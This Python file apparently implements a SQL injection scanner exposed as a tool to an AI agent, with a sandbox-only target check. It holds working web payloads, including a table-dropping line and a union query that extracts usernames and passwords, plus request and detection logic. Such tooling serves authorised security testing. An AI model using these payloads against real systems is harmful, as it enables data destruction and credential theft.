"""
SQL Injection Testing Tool for Cyber-DGM
Automated SQL injection vulnerability detection with safety validation.
"""

import subprocess
import urllib.parse
import re
from typing import Optional, List, Dict, Any
import sys
import os

# Add parent directory to path for imports
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from utils.safety_checks import (
    safe_target_check,
    SafetyValidationError
)


# Common SQL injection payloads
SQLI_PAYLOADS = {
    "error_based": [
        "'",
        "\"",
        "'--",
        "\"--",
        "' OR '1'='1",
        "' OR '1'='1'--",
        "' OR '1'='1'/*",
        "\" OR \"1\"=\"1",
        "1' OR '1'='1",
        "1 OR 1=1",
        "' OR 1=1--",
        "' OR 'x'='x",
        "') OR ('1'='1",
        "' AND '1'='2",
    ],
    "union_based": [
        "' UNION SELECT NULL--",
        "' UNION SELECT NULL,NULL--",
        "' UNION SELECT NULL,NULL,NULL--",
        "' UNION SELECT 1,2,3--",
        "' UNION ALL SELECT NULL--",
        "1' UNION SELECT username,password FROM users--",
    ],
    "blind_boolean": [
        "' AND 1=1--",
        "' AND 1=2--",
        "' AND 'a'='a",
        "' AND 'a'='b",
        "1' AND 1=1--",
        "1' AND 1=2--",
    ],
    "blind_time": [
        "'; WAITFOR DELAY '0:0:5'--",
        "' OR SLEEP(5)--",
        "1' AND SLEEP(5)--",
        "'; SELECT SLEEP(5)--",
        "1; WAITFOR DELAY '0:0:5'--",
    ],
    "stacked": [
        "'; DROP TABLE users--",
        "'; SELECT * FROM users--",
        "1; SELECT * FROM information_schema.tables--",
    ],
}

# SQL error signatures
SQL_ERRORS = [
    # MySQL
    "you have an error in your sql syntax",
    "warning: mysql",
    "unclosed quotation mark",
    "mysql_fetch",
    "mysql_num_rows",
    "mysql_query",
    # PostgreSQL
    "pg_query",
    "pg_exec",
    "postgresql",
    "psql",
    # MSSQL
    "microsoft sql server",
    "sqlserver",
    "odbc sql server driver",
    "mssql_query",
    # Oracle
    "ora-00933",
    "ora-00921",
    "ora-01756",
    "oracle error",
    # SQLite
    "sqlite3",
    "sqlite_query",
    "sqlite.exception",
    # Generic
    "sql syntax",
    "syntax error",
    "unexpected end of sql",
    "quoted string not properly terminated",
    "invalid query",
    "sql error",
]


def tool_info() -> dict:
    """
    Return tool metadata for the LLM.

    Returns:
        Dictionary containing tool name, description, and input schema
    """
    return {
        "name": "sqli_test",
        "description": """SQL Injection vulnerability testing tool.

CAPABILITIES:
- Error-based SQL injection detection
- Union-based SQL injection testing
- Blind boolean-based testing
- Blind time-based testing
- Multiple database support (MySQL, PostgreSQL, MSSQL, Oracle, SQLite)

SAFETY: Only tests URLs within the authorized sandbox network.

TECHNIQUES:
- 'error': Error-based detection (default)
- 'union': Union-based injection
- 'blind_boolean': Boolean-based blind injection
- 'blind_time': Time-based blind injection
- 'all': Test all techniques

EXAMPLES:
- Basic test: sqli_test(url="http://172.28.0.20/login.php", param="username")
- Full test: sqli_test(url="http://172.28.0.20/search.php", param="q", technique="all")
- POST test: sqli_test(url="http://172.28.0.20/login", param="user", method="POST")
""",
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "Target URL with vulnerable parameter"
                },
                "param": {
                    "type": "string",
                    "description": "Parameter name to test for SQL injection"
                },
                "technique": {
                    "type": "string",
                    "enum": ["error", "union", "blind_boolean", "blind_time", "all"],
                    "description": "SQL injection technique to use. Default: error"
                },
                "method": {
                    "type": "string",
                    "enum": ["GET", "POST"],
                    "description": "HTTP method. Default: GET"
                },
                "data": {
                    "type": "string",
                    "description": "Additional POST data (param=value&param2=value2)"
                },
                "cookie": {
                    "type": "string",
                    "description": "Cookie string to include"
                }
            },
            "required": ["url", "param"]
        }
    }


def extract_hostname(url: str) -> str:
    """Extract hostname from URL."""
    parsed = urllib.parse.urlparse(url)
    return parsed.netloc.split(':')[0]


def make_request(
    url: str,
    method: str = "GET",
    data: Optional[str] = None,
    cookie: Optional[str] = None,
    timeout: int = 10
) -> Dict[str, Any]:
    """
    Make an HTTP request using curl.

    Returns:
        Dictionary with status, body, and timing
    """
    import time

    cmd = ["curl", "-s", "-i", "-L", "--max-time", str(timeout)]

    if method == "POST":
        cmd.extend(["-X", "POST"])
        if data:
            cmd.extend(["-d", data])

    if cookie:
        cmd.extend(["-H", f"Cookie: {cookie}"])

    cmd.extend(["-A", "Mozilla/5.0 (compatible; CyberDGM/1.0)"])
    cmd.append(url)

    start_time = time.time()

    try:
        result = subprocess.run(
            cmd,
            capture_output=True,
            text=True,
            timeout=timeout + 5
        )
        elapsed = time.time() - start_time

        output = result.stdout
        parts = output.split("\r\n\r\n", 1)
        body = parts[1] if len(parts) > 1 else output

        # Parse status
        status_match = re.search(r'HTTP/\d\.?\d?\s+(\d+)', parts[0] if parts else "")
        status = int(status_match.group(1)) if status_match else 0

        return {
            "status": status,
            "body": body,
            "elapsed": elapsed,
            "error": None
        }
    except subprocess.TimeoutExpired:
        return {
            "status": 0,
            "body": "",
            "elapsed": timeout,
            "error": "timeout"
        }
    except Exception as e:
        return {
            "status": 0,
            "body": "",
            "elapsed": 0,
            "error": str(e)
        }


def check_sql_error(response_body: str) -> Optional[str]:
    """
    Check response for SQL error messages.

    Returns:
        Error type if found, None otherwise
    """
    body_lower = response_body.lower()
    for error in SQL_ERRORS:
        if error in body_lower:
            return error
    return None


def build_injection_url(base_url: str, param: str, payload: str, method: str = "GET") -> str:
    """Build URL with injected payload."""
    if method == "GET":
        parsed = urllib.parse.urlparse(base_url)
        query_params = urllib.parse.parse_qs(parsed.query)
        query_params[param] = [payload]

        new_query = urllib.parse.urlencode(query_params, doseq=True)
        return urllib.parse.urlunparse(
            (parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment)
        )
    return base_url


def test_error_based(
    url: str,
    param: str,
    method: str = "GET",
    data: Optional[str] = None,
    cookie: Optional[str] = None
) -> List[Dict]:
    """Test for error-based SQL injection."""
    results = []

    for payload in SQLI_PAYLOADS["error_based"][:10]:  # Limit payloads
        if method == "GET":
            test_url = build_injection_url(url, param, payload)
            response = make_request(test_url, method, cookie=cookie)
        else:
            test_data = f"{param}={urllib.parse.quote(payload)}"
            if data:
                test_data = f"{data}&{test_data}"
            response = make_request(url, method, data=test_data, cookie=cookie)

        error_found = check_sql_error(response["body"])
        if error_found:
            results.append({
                "type": "error_based",
                "payload": payload,
                "error": error_found,
                "vulnerable": True
            })

    return results


def test_blind_boolean(
    url: str,
    param: str,
    method: str = "GET",
    data: Optional[str] = None,
    cookie: Optional[str] = None
) -> List[Dict]:
    """Test for boolean-based blind SQL injection."""
    results = []

    # Get baseline response
    baseline = make_request(url, method, data, cookie)
    baseline_length = len(baseline["body"])

    # Test true condition
    true_payload = "' AND 1=1--"
    if method == "GET":
        true_url = build_injection_url(url, param, true_payload)
        true_response = make_request(true_url, method, cookie=cookie)
    else:
        true_data = f"{param}={urllib.parse.quote(true_payload)}"
        if data:
            true_data = f"{data}&{true_data}"
        true_response = make_request(url, method, data=true_data, cookie=cookie)

    # Test false condition
    false_payload = "' AND 1=2--"
    if method == "GET":
        false_url = build_injection_url(url, param, false_payload)
        false_response = make_request(false_url, method, cookie=cookie)
    else:
        false_data = f"{param}={urllib.parse.quote(false_payload)}"
        if data:
            false_data = f"{data}&{false_data}"
        false_response = make_request(url, method, data=false_data, cookie=cookie)

    # Compare responses
    true_length = len(true_response["body"])
    false_length = len(false_response["body"])

    # Significant difference indicates vulnerability
    if abs(true_length - false_length) > 50 or true_response["status"] != false_response["status"]:
        results.append({
            "type": "blind_boolean",
            "true_payload": true_payload,
            "false_payload": false_payload,
            "true_length": true_length,
            "false_length": false_length,
            "vulnerable": True
        })

    return results


def test_blind_time(
    url: str,
    param: str,
    method: str = "GET",
    data: Optional[str] = None,
    cookie: Optional[str] = None
) -> List[Dict]:
    """Test for time-based blind SQL injection."""
    results = []

    # Get baseline timing
    baseline = make_request(url, method, data, cookie, timeout=15)
    baseline_time = baseline["elapsed"]

    # Test sleep payloads
    for payload in SQLI_PAYLOADS["blind_time"][:3]:  # Limit time-based tests
        if method == "GET":
            test_url = build_injection_url(url, param, payload)
            response = make_request(test_url, method, cookie=cookie, timeout=15)
        else:
            test_data = f"{param}={urllib.parse.quote(payload)}"
            if data:
                test_data = f"{data}&{test_data}"
            response = make_request(url, method, data=test_data, cookie=cookie, timeout=15)

        # Check if response was significantly delayed
        if response["elapsed"] > baseline_time + 4:  # 4+ seconds delay
            results.append({
                "type": "blind_time",
                "payload": payload,
                "baseline_time": baseline_time,
                "response_time": response["elapsed"],
                "vulnerable": True
            })
            break  # One confirmed is enough

    return results


def tool_function(
    url: str,
    param: str,
    technique: str = "error",
    method: str = "GET",
    data: Optional[str] = None,
    cookie: Optional[str] = None
) -> str:
    """
    Test for SQL injection vulnerabilities.

    Args:
        url: Target URL
        param: Parameter to test
        technique: Testing technique
        method: HTTP method
        data: POST data
        cookie: Cookie string

    Returns:
        Test results
    """
    try:
        # Safety validation
        hostname = extract_hostname(url)
        safe_target_check(hostname)

        results = [
            "=== SQL Injection Test ===",
            f"Target: {url}",
            f"Parameter: {param}",
            f"Method: {method}",
            f"Technique: {technique}",
            ""
        ]

        vulnerabilities = []
        techniques_to_test = []

        if technique == "all":
            techniques_to_test = ["error", "blind_boolean", "blind_time"]
        else:
            techniques_to_test = [technique]

        for tech in techniques_to_test:
            results.append(f"--- Testing: {tech} ---")

            if tech == "error":
                vulns = test_error_based(url, param, method, data, cookie)
            elif tech == "blind_boolean":
                vulns = test_blind_boolean(url, param, method, data, cookie)
            elif tech == "blind_time":
                vulns = test_blind_time(url, param, method, data, cookie)
            elif tech == "union":
                # Union testing is similar to error-based
                vulns = []
                for payload in SQLI_PAYLOADS["union_based"][:5]:
                    if method == "GET":
                        test_url = build_injection_url(url, param, payload)
                        response = make_request(test_url, method, cookie=cookie)
                    else:
                        test_data = f"{param}={urllib.parse.quote(payload)}"
                        response = make_request(url, method, data=test_data, cookie=cookie)

                    # Check for signs of successful union injection
                    if "null" in response["body"].lower() or re.search(r'\d,\d,\d', response["body"]):
                        vulns.append({
                            "type": "union",
                            "payload": payload,
                            "vulnerable": True
                        })
            else:
                vulns = []

            if vulns:
                vulnerabilities.extend(vulns)
                for v in vulns:
                    results.append(f"  [VULNERABLE] {v['type']}")
                    results.append(f"    Payload: {v.get('payload', 'N/A')}")
                    if 'error' in v:
                        results.append(f"    Error: {v['error']}")
            else:
                results.append(f"  No vulnerabilities found with {tech}")

        # Summary
        results.append("")
        results.append("=== Summary ===")
        if vulnerabilities:
            results.append(f"VULNERABLE: Found {len(vulnerabilities)} potential SQL injection(s)")
            results.append("Recommendation: Use parameterized queries/prepared statements")
        else:
            results.append("No SQL injection vulnerabilities detected")
            results.append("Note: This doesn't guarantee the parameter is safe")

        return "\n".join(results)

    except SafetyValidationError as e:
        return f"SECURITY ERROR: {str(e)}\nTarget must be within sandbox network"
    except Exception as e:
        return f"Error during SQL injection test: {str(e)}"


def _test():
    """Test the sqli_test tool."""
    print("Testing sqli_test tool...")

    info = tool_info()
    print(f"Tool: {info['name']}")
    print(f"Required: {info['input_schema']['required']}")

    # Test safety validation
    print("\n--- Safety test ---")
    result = tool_function("http://8.8.8.8/login.php", "user")
    print(result)


if __name__ == "__main__":
    _test()
